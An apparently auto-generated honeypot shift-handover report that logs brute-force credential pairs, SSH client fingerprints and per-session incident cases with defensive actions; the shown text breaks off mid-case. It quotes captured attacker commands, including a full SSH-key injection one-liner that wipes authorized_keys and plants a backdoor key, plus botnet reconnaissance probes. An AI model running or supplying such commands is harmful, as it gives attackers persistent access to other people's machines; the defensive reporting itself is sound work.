# 🛡 THIR · SOC Shift Handover Report

| Field | Value |
|---|---|
| **Report Date** | 2026-12-19 |
| **Generated At** | 2026-12-19T16:14:49Z |
| **Shift Time** | 16:14 UTC |
| **Honeypot Status** | ✅ HEALTHY |
| **Source** | Cowrie SSH Honeypot · Oracle Cloud HA · Port 2222 |

---

## 📊 Executive Summary

| Metric | Value |
|---|---|
| Total Sessions Captured | **203** |
| Confirmed Threats | **161** |
| False Positives Filtered | **42** (20.7%) |
| Unique Attacker IPs | **148** |
| Countries of Origin | **33** |
| High Severity Cases | **85** |
| Medium Severity Cases | **0** |
| Low Severity Cases | **118** |
| Malware Samples Analyzed | **9** HIGH · **26** MED · 0 empty upload attempt(s) |

---

## 🔑 Credential Intelligence

| Metric | Value |
|---|---|
| Total Auth Attempts | **1291** |
| Unique Credential Pairs | **1233** |
| Unique Usernames | **906** |
| Unique Passwords | **885** |
| Successful Auth Pairs | **1258** |

**Top Usernames:**

| Username | Attempts |
|---|---|
| `root` | 82 |
| `admin` | 28 |
| `test` | 15 |
| `ubuntu` | 9 |
| `GET / HTTP/1.1` | 8 |

**Top Passwords:**

| Password | Attempts |
|---|---|
| `test` | 13 |
| `Admin@1234` | 12 |
| `123456` | 11 |
| `admin` | 10 |
| `Host: 129.80.119.236:23` | 9 |

**Top Credential Pairs:**

| Username | Password | Attempts |
|---|---|---|
| `test` | `test` | 13 |
| `admin` | `Admin@1234` | 12 |
| `admin` | `admin` | 8 |
| `backups` | `123456` | 6 |
| `root` | `xc3511` | 5 |

**⚠️ Successful Auth Pairs (Priority — cross-reference with IR cases):**

| Username | Password | Source IP | Timestamp |
|---|---|---|---|
| `monitor` | `monitor` | `93.123.109.181` | 2026-12-19T02:56:59 |
| `GET /admin/v2/clusters HTTP/1.1` | `Host: 129.80.119.236:23` | `35.210.78.230` | 2026-12-19T03:00:13 |
| `epsuser` | `epsuser123` | `93.123.109.181` | 2026-12-19T03:03:52 |
| `admin` | `Admin@1234` | `77.90.185.29` | 2026-12-19T03:04:27 |
| `backups` | `123456` | `138.226.239.234` | 2026-12-19T03:04:58 |
| `test` | `test` | `10.0.0.73` | 2026-12-19T03:05:13 |
| `test` | `test` | `138.226.239.234` | 2026-12-19T03:05:24 |
| `admin` | `Admin@1234` | `10.0.0.73` | 2026-12-19T03:06:36 |
| `admin` | `admin` | `138.226.239.234` | 2026-12-19T03:06:52 |
| `epsuser` | `epsuser@123` | `93.123.109.181` | 2026-12-19T03:07:17 |
| `epsuser` | `12345678` | `93.123.109.181` | 2026-12-19T03:10:15 |
| `root` | `passw0rd321` | `103.158.132.160` | 2026-12-19T03:10:29 |
| `root` | `1Uo9c9gW2lht` | `103.158.132.162` | 2026-12-19T03:10:31 |
| `epsuser` | `12345` | `93.123.109.181` | 2026-12-19T03:13:37 |
| `test` | `test` | `93.123.109.181` | 2026-12-19T03:16:45 |
| `ftptest` | `ftptest` | `93.123.109.181` | 2026-12-19T03:19:56 |
| `debian` | `debian` | `93.123.109.181` | 2026-12-19T03:22:57 |
| `GET /admin/v2/clusters HTTP/1.1` | `Host: 129.80.119.236:23` | `35.210.19.110` | 2026-12-19T03:25:13 |
| `ftpuser` | `ftpuser` | `93.123.109.181` | 2026-12-19T03:26:11 |
| `nvidia` | `nvidia` | `93.123.109.181` | 2026-12-19T03:29:22 |
_… 1238 more successful pair(s) in credentials.json_

---

## 🖥 SSH Fingerprint Intelligence

| Metric | Value |
|---|---|
| Total Sessions Parsed | **203** |
| Sessions with Fingerprint | **20** |
| Unique HASSH Fingerprints | **20** |

**Client Family Distribution:**

| Client Family | Sessions |
|---|---|
| Go SSH scanner | 45 |
| OpenSSH | 24 |
| Unknown | 8 |
| libssh | 7 |
| Paramiko (Python) | 2 |

**⚠️ Botnet/Scanner KEX Signatures Detected:**

| HASSH | Signature | Sessions | IPs |
|---|---|---|---|
| `f02b0c462905...` | libssh-based | 23 | 23 |
| `16443846184e...` | Generic scanner | 15 | 8 |
| `7d01d047ace6...` | Mirai/variant | 15 | 4 |
| `084386fa7ae5...` | Mirai/variant | 4 | 3 |
| `03a80b21afa8...` | Modern SSH client | 4 | 2 |

**Top Fingerprints:**

| HASSH | Client | Sessions | IPs | Botnet Sig |
|---|---|---|---|---|
| `f02b0c462905...` | OpenSSH | 23 | 23 | libssh-based |
| `16443846184e...` | Go SSH scanner | 15 | 8 | Generic scanner |
| `7d01d047ace6...` | Go SSH scanner | 15 | 4 | Mirai/variant |
| `084386fa7ae5...` | Go SSH scanner | 4 | 3 | Mirai/variant |
| `95420f9d932d...` | Unknown | 4 | 4 | — |
| `03a80b21afa8...` | libssh | 4 | 2 | Modern SSH client |
| `e54ef3ec27fe...` | Go SSH scanner | 3 | 3 | Generic scanner |
| `dd9bcf093c35...` | Unknown | 3 | 3 | Mirai/variant |

---

## ⚔️ Attack Campaign Intelligence

| Metric | Value |
|---|---|
| Total Command Clusters | **20** |
| Campaign Clusters | **2** |
| Highest Severity | **HIGH** |

**Active Campaigns:**

| Campaign | Severity | Sessions | IPs | TTPs |
|---|---|---|---|---|
| **Mirai/IoT Botnet** | 🔴 HIGH | 1 | 1 | `T1082, T1592, T1105, T1059.004` |
| **mdrfckr SSH Key Injection** | 🔴 HIGH | 3 | 3 | `T1021.004, T1078, T1070, T1140` |

**🔴 HIGH · Mirai/IoT Botnet**

> Mirai-family IoT botnet. Executes busybox payloads for DDoS bot recruitment.

Representative commands:
```
enable
```
```
system
```
```
shell
```
```
sh
```
```
cat /proc/mounts; /bin/busybox RQCGD
```
Source IPs: `190.120.188.158`

**🔴 HIGH · mdrfckr SSH Key Injection**

> Backdoor SSH key injection campaign. Wipes existing authorized_keys and injects attacker public key.

Representative commands:
```
cd ~; chattr -ia .ssh; lockr -ia .ssh
```
```
cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~
```
Source IPs: `67.52.95.38`, `103.248.120.6`, `158.178.141.16`

---

## 🌐 ASN Cluster Intelligence

| Metric | Value |
|---|---|
| Total IPs Analysed | **148** |
| Unique ASNs | **76** |
| High-Risk ASNs | **54** |
| Anon Infrastructure ASNs | **0** |

**Top Attack ASNs:**

| ASN | Provider | IPs | Risk |
|---|---|---|---|
| `AS0` |  | 29 | HIGH |
| `AS14061` | DigitalOcean, LLC | 7 | HIGH |
| `AS396982` | Google LLC | 7 | HIGH |
| `AS8075` | Microsoft Corporation | 6 | HIGH |
| `AS4134` | CHINANET BACKBONE | 4 | MEDIUM |
| `AS12389` | PJSC Rostelecom | 4 | LOW |
| `AS213412` | ONYPHE SAS | 4 | LOW |
| `AS15169` | Google LLC | 3 | HIGH |

---

---

## 🚨 Priority Cases — Immediate Attention (80)

> Cases with auth success, command execution, or file downloads.
> Each requires individual review. Never grouped.

### 🔴 HIGH · IR-7040535e24bc

| Field | Detail |
|---|---|
| **Source IP** | `93.123.109[.]181` |
| **First Seen** | 2026-12-19 02:56 |
| **Last Seen** | 2026-12-19 02:57 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `/bin/./uname -s -v -n -r -m` |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-19 02:56:58` | `cowrie.session.connect` |
| `2026-12-19 02:56:58` | `cowrie.client.version` |
| `2026-12-19 02:56:58` | `cowrie.client.kex` |
| `2026-12-19 02:56:59` | `cowrie.login.success` |
| `2026-12-19 02:56:59` | `cowrie.session.params` |
| `2026-12-19 02:56:59` | `cowrie.command.input` |
| `2026-12-19 02:57:00` | `cowrie.log.closed` |
| `2026-12-19 02:57:00` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `93.123.109[.]181` to AbuseIPDB if not already reported
- [ ] Block `93.123.109[.]181` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-932a9363a67e

| Field | Detail |
|---|---|
| **Source IP** | `35.210.78[.]230` |
| **First Seen** | 2026-12-19 03:00 |
| **Last Seen** | 2026-12-19 03:00 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `Accept: application/json, Connection: close` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-19 03:00:13` | `cowrie.session.connect` |
| `2026-12-19 03:00:13` | `cowrie.login.success` |
| `2026-12-19 03:00:14` | `cowrie.session.params` |
| `2026-12-19 03:00:14` | `cowrie.command.input` |
| `2026-12-19 03:00:14` | `cowrie.command.failed` |
| `2026-12-19 03:00:14` | `cowrie.command.input` |
| `2026-12-19 03:00:14` | `cowrie.command.failed` |
| `2026-12-19 03:00:14` | `cowrie.command.input` |
| `2026-12-19 03:00:14` | `cowrie.log.closed` |
| `2026-12-19 03:00:14` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `35.210.78[.]230` to AbuseIPDB if not already reported
- [ ] Block `35.210.78[.]230` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-2c829aff4998

| Field | Detail |
|---|---|
| **Source IP** | `77.90.185[.]29` |
| **First Seen** | 2026-12-19 03:04 |
| **Last Seen** | 2026-12-19 03:04 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-19 03:04:27` | `cowrie.session.connect` |
| `2026-12-19 03:04:27` | `cowrie.client.version` |
| `2026-12-19 03:04:27` | `cowrie.client.kex` |
| `2026-12-19 03:04:27` | `cowrie.login.success` |
| `2026-12-19 03:04:28` | `cowrie.direct-tcpip.request` |
| `2026-12-19 03:04:28` | `cowrie.direct-tcpip.ja4` |
| `2026-12-19 03:04:28` | `cowrie.direct-tcpip.data` |
| `2026-12-19 03:04:28` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `77.90.185[.]29` to AbuseIPDB if not already reported
- [ ] Block `77.90.185[.]29` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-e76159ad6441

| Field | Detail |
|---|---|
| **Source IP** | `138.226.239[.]234` |
| **First Seen** | 2026-12-19 03:04 |
| **Last Seen** | 2026-12-19 03:04 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-19 03:04:57` | `cowrie.session.connect` |
| `2026-12-19 03:04:57` | `cowrie.client.version` |
| `2026-12-19 03:04:57` | `cowrie.client.kex` |
| `2026-12-19 03:04:58` | `cowrie.login.success` |
| `2026-12-19 03:04:58` | `cowrie.direct-tcpip.request` |
| `2026-12-19 03:04:58` | `cowrie.direct-tcpip.ja4` |
| `2026-12-19 03:04:58` | `cowrie.direct-tcpip.data` |
| `2026-12-19 03:04:58` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `138.226.239[.]234` to AbuseIPDB if not already reported
- [ ] Block `138.226.239[.]234` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-2225b97efa19

| Field | Detail |
|---|---|
| **Source IP** | `103.158.132[.]160` |
| **First Seen** | 2026-12-19 03:10 |
| **Last Seen** | 2026-12-19 03:10 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-19 03:10:28` | `cowrie.session.connect` |
| `2026-12-19 03:10:28` | `cowrie.client.version` |
| `2026-12-19 03:10:28` | `cowrie.client.kex` |
| `2026-12-19 03:10:29` | `cowrie.login.success` |
| `2026-12-19 03:10:31` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `103.158.132[.]160` to AbuseIPDB if not already reported
- [ ] Block `103.158.132[.]160` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-43fbb653fbec

| Field | Detail |
|---|---|
| **Source IP** | `103.158.132[.]162` |
| **First Seen** | 2026-12-19 03:10 |
| **Last Seen** | 2026-12-19 03:10 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-19 03:10:30` | `cowrie.session.connect` |
| `2026-12-19 03:10:30` | `cowrie.client.version` |
| `2026-12-19 03:10:30` | `cowrie.client.kex` |
| `2026-12-19 03:10:31` | `cowrie.login.success` |
| `2026-12-19 03:10:31` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `103.158.132[.]162` to AbuseIPDB if not already reported
- [ ] Block `103.158.132[.]162` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-5e1a7c0d157e

| Field | Detail |
|---|---|
| **Source IP** | `93.123.109[.]181` |
| **First Seen** | 2026-12-19 03:16 |
| **Last Seen** | 2026-12-19 03:16 |
| **Session Duration** | 6s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-19 03:16:41` | `cowrie.session.connect` |
| `2026-12-19 03:16:41` | `cowrie.client.version` |
| `2026-12-19 03:16:41` | `cowrie.client.kex` |
| `2026-12-19 03:16:45` | `cowrie.login.success` |
| `2026-12-19 03:16:48` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `93.123.109[.]181` to AbuseIPDB if not already reported
- [ ] Block `93.123.109[.]181` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-a044d666f69d

| Field | Detail |
|---|---|
| **Source IP** | `35.210.19[.]110` |
| **First Seen** | 2026-12-19 03:25 |
| **Last Seen** | 2026-12-19 03:25 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `Accept: application/json, Connection: close` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-19 03:25:13` | `cowrie.session.connect` |
| `2026-12-19 03:25:13` | `cowrie.login.success` |
| `2026-12-19 03:25:13` | `cowrie.session.params` |
| `2026-12-19 03:25:13` | `cowrie.command.input` |
| `2026-12-19 03:25:13` | `cowrie.command.failed` |
| `2026-12-19 03:25:13` | `cowrie.command.input` |
| `2026-12-19 03:25:13` | `cowrie.command.failed` |
| `2026-12-19 03:25:13` | `cowrie.command.input` |
| `2026-12-19 03:25:13` | `cowrie.log.closed` |
| `2026-12-19 03:25:13` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `35.210.19[.]110` to AbuseIPDB if not already reported
- [ ] Block `35.210.19[.]110` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-4ed8d63ff025

| Field | Detail |
|---|---|
| **Source IP** | `93.123.109[.]181` |
| **First Seen** | 2026-12-19 04:01 |
| **Last Seen** | 2026-12-19 04:01 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `/bin/./uname -s -v -n -r -m` |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-19 04:01:14` | `cowrie.session.connect` |
| `2026-12-19 04:01:14` | `cowrie.client.version` |
| `2026-12-19 04:01:14` | `cowrie.client.kex` |
| `2026-12-19 04:01:14` | `cowrie.login.success` |
| `2026-12-19 04:01:15` | `cowrie.session.params` |
| `2026-12-19 04:01:15` | `cowrie.command.input` |
| `2026-12-19 04:01:15` | `cowrie.log.closed` |
| `2026-12-19 04:01:15` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `93.123.109[.]181` to AbuseIPDB if not already reported
- [ ] Block `93.123.109[.]181` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-e2a0c784a7af

| Field | Detail |
|---|---|
| **Source IP** | `101.96.193[.]183` |
| **First Seen** | 2026-12-19 04:04 |
| **Last Seen** | 2026-12-19 04:04 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-19 04:04:44` | `cowrie.session.connect` |
| `2026-12-19 04:04:44` | `cowrie.client.version` |
| `2026-12-19 04:04:44` | `cowrie.client.kex` |
| `2026-12-19 04:04:45` | `cowrie.login.success` |
| `2026-12-19 04:04:45` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `101.96.193[.]183` to AbuseIPDB if not already reported
- [ ] Block `101.96.193[.]183` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-e828885368f1

| Field | Detail |
|---|---|
| **Source IP** | `66.116.252[.]157` |
| **First Seen** | 2026-12-19 04:09 |
| **Last Seen** | 2026-12-19 04:09 |
| **Session Duration** | 11s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-19 04:09:10` | `cowrie.session.connect` |
| `2026-12-19 04:09:12` | `cowrie.client.version` |
| `2026-12-19 04:09:12` | `cowrie.client.kex` |
| `2026-12-19 04:09:20` | `cowrie.login.success` |
| `2026-12-19 04:09:22` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `66.116.252[.]157` to AbuseIPDB if not already reported
- [ ] Block `66.116.252[.]157` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-3aaa432527f3

| Field | Detail |
|---|---|
| **Source IP** | `45.198.224[.]192` |
| **First Seen** | 2026-12-19 04:12 |
| **Last Seen** | 2026-12-19 04:12 |
| **Session Duration** | 4s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `echo QZ9$((3+4)), (3+4` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-19 04:12:44` | `cowrie.session.connect` |
| `2026-12-19 04:12:44` | `cowrie.login.success` |
| `2026-12-19 04:12:45` | `cowrie.session.params` |
| `2026-12-19 04:12:45` | `cowrie.command.input` |
| `2026-12-19 04:12:45` | `cowrie.command.input` |
| `2026-12-19 04:12:49` | `cowrie.log.closed` |
| `2026-12-19 04:12:49` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `45.198.224[.]192` to AbuseIPDB if not already reported
- [ ] Block `45.198.224[.]192` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-ea4f48d10d0e

| Field | Detail |
|---|---|
| **Source IP** | `190.120.188[.]158` |
| **First Seen** | 2026-12-19 04:24 |
| **Last Seen** | 2026-12-19 04:25 |
| **Session Duration** | 31s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `enable, system, shell, sh, cat /proc/mounts; /bin/busybox RQCGD` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1083 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-19 04:24:57` | `cowrie.session.connect` |
| `2026-12-19 04:24:57` | `cowrie.telnet.option` |
| `2026-12-19 04:24:57` | `cowrie.login.success` |
| `2026-12-19 04:24:58` | `cowrie.session.params` |
| `2026-12-19 04:24:58` | `cowrie.command.input` |
| `2026-12-19 04:24:58` | `cowrie.command.failed` |
| `2026-12-19 04:24:58` | `cowrie.command.input` |
| `2026-12-19 04:24:58` | `cowrie.command.failed` |
| `2026-12-19 04:24:58` | `cowrie.command.input` |
| `2026-12-19 04:24:58` | `cowrie.command.failed` |
| `2026-12-19 04:24:58` | `cowrie.command.input` |
| `2026-12-19 04:24:58` | `cowrie.command.input` |
| `2026-12-19 04:25:29` | `cowrie.log.closed` |
| `2026-12-19 04:25:29` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `190.120.188[.]158` to AbuseIPDB if not already reported
- [ ] Block `190.120.188[.]158` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-8a8a3012850f

| Field | Detail |
|---|---|
| **Source IP** | `222.167.212[.]159` |
| **First Seen** | 2026-12-19 04:27 |
| **Last Seen** | 2026-12-19 04:27 |
| **Session Duration** | 12s |
| **Login Attempts** | 2 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `/ip cloud print, ifconfig, uname -a, cat /proc/cpuinfo, ps | grep '[Mm]iner'` |
| **TTPs (MITRE)** | T1057 · T1078 · T1083 · T1110.001 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-19 04:27:34` | `cowrie.session.connect` |
| `2026-12-19 04:27:34` | `cowrie.client.version` |
| `2026-12-19 04:27:34` | `cowrie.client.kex` |
| `2026-12-19 04:27:36` | `cowrie.login.failed` |
| `2026-12-19 04:27:37` | `cowrie.login.success` |
| `2026-12-19 04:27:38` | `cowrie.session.params` |
| `2026-12-19 04:27:38` | `cowrie.command.input` |
| `2026-12-19 04:27:38` | `cowrie.command.failed` |
| `2026-12-19 04:27:38` | `cowrie.log.closed` |
| `2026-12-19 04:27:39` | `cowrie.session.params` |
| `2026-12-19 04:27:39` | `cowrie.command.input` |
| `2026-12-19 04:27:39` | `cowrie.log.closed` |
| `2026-12-19 04:27:40` | `cowrie.session.params` |
| `2026-12-19 04:27:40` | `cowrie.command.input` |
| `2026-12-19 04:27:40` | `cowrie.log.closed` |
| … | _19 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `222.167.212[.]159` to AbuseIPDB if not already reported
- [ ] Block `222.167.212[.]159` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-d9780b6d5065

| Field | Detail |
|---|---|
| **Source IP** | `35.210.176[.]64` |
| **First Seen** | 2026-12-19 04:28 |
| **Last Seen** | 2026-12-19 04:28 |
| **Session Duration** | 4s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-19 04:28:06` | `cowrie.session.connect` |
| `2026-12-19 04:28:06` | `cowrie.client.version` |
| `2026-12-19 04:28:06` | `cowrie.client.kex` |
| `2026-12-19 04:28:10` | `cowrie.login.success` |
| `2026-12-19 04:28:10` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `35.210.176[.]64` to AbuseIPDB if not already reported
- [ ] Block `35.210.176[.]64` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-28c1920f1087

| Field | Detail |
|---|---|
| **Source IP** | `209.38.217[.]18` |
| **First Seen** | 2026-12-19 04:29 |
| **Last Seen** | 2026-12-19 04:29 |
| **Session Duration** | 11s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-19 04:29:26` | `cowrie.session.connect` |
| `2026-12-19 04:29:32` | `cowrie.login.success` |
| `2026-12-19 04:29:33` | `cowrie.session.params` |
| `2026-12-19 04:29:37` | `cowrie.log.closed` |
| `2026-12-19 04:29:37` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `209.38.217[.]18` to AbuseIPDB if not already reported
- [ ] Block `209.38.217[.]18` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-5da72b4b02ed

| Field | Detail |
|---|---|
| **Source IP** | `209.38.217[.]18` |
| **First Seen** | 2026-12-19 04:30 |
| **Last Seen** | 2026-12-19 04:30 |
| **Session Duration** | 7s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `From: <sip:nm@nm>;tag=root, To: <sip:nm2@nm2>, Call-ID: 50000, CSeq: 42 OPTIONS, Max-Forwards: 70` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-19 04:30:31` | `cowrie.session.connect` |
| `2026-12-19 04:30:31` | `cowrie.login.success` |
| `2026-12-19 04:30:31` | `cowrie.session.params` |
| `2026-12-19 04:30:31` | `cowrie.command.input` |
| `2026-12-19 04:30:31` | `cowrie.command.failed` |
| `2026-12-19 04:30:31` | `cowrie.command.input` |
| `2026-12-19 04:30:31` | `cowrie.command.failed` |
| `2026-12-19 04:30:31` | `cowrie.command.input` |
| `2026-12-19 04:30:31` | `cowrie.command.failed` |
| `2026-12-19 04:30:31` | `cowrie.command.input` |
| `2026-12-19 04:30:31` | `cowrie.command.failed` |
| `2026-12-19 04:30:31` | `cowrie.command.input` |
| `2026-12-19 04:30:31` | `cowrie.command.failed` |
| `2026-12-19 04:30:32` | `cowrie.command.input` |
| `2026-12-19 04:30:32` | `cowrie.command.failed` |
| … | _7 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `209.38.217[.]18` to AbuseIPDB if not already reported
- [ ] Block `209.38.217[.]18` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-f8fb9e40256b

| Field | Detail |
|---|---|
| **Source IP** | `164.92.248[.]94` |
| **First Seen** | 2026-12-19 04:30 |
| **Last Seen** | 2026-12-19 04:30 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `User-Agent: Mozilla/5.0 (compatible; Odin; hxxps://docs.getodin.com/), Accept: */*, Accept-Encoding: gzip` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-19 04:30:39` | `cowrie.session.connect` |
| `2026-12-19 04:30:39` | `cowrie.login.success` |
| `2026-12-19 04:30:40` | `cowrie.session.params` |
| `2026-12-19 04:30:40` | `cowrie.command.input` |
| `2026-12-19 04:30:40` | `cowrie.command.input` |
| `2026-12-19 04:30:40` | `cowrie.command.failed` |
| `2026-12-19 04:30:40` | `cowrie.command.input` |
| `2026-12-19 04:30:40` | `cowrie.command.failed` |
| `2026-12-19 04:30:40` | `cowrie.command.input` |
| `2026-12-19 04:30:41` | `cowrie.log.closed` |
| `2026-12-19 04:30:41` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `164.92.248[.]94` to AbuseIPDB if not already reported
- [ ] Block `164.92.248[.]94` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-30a476339d84

| Field | Detail |
|---|---|
| **Source IP** | `104.248.37[.]165` |
| **First Seen** | 2026-12-19 04:30 |
| **Last Seen** | 2026-12-19 04:30 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `User-Agent: Go-http-client/1.1, Connection: close` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-19 04:30:40` | `cowrie.session.connect` |
| `2026-12-19 04:30:40` | `cowrie.login.success` |
| `2026-12-19 04:30:41` | `cowrie.session.params` |
| `2026-12-19 04:30:41` | `cowrie.command.input` |
| `2026-12-19 04:30:41` | `cowrie.command.failed` |
| `2026-12-19 04:30:41` | `cowrie.command.input` |
| `2026-12-19 04:30:41` | `cowrie.command.failed` |
| `2026-12-19 04:30:41` | `cowrie.command.input` |
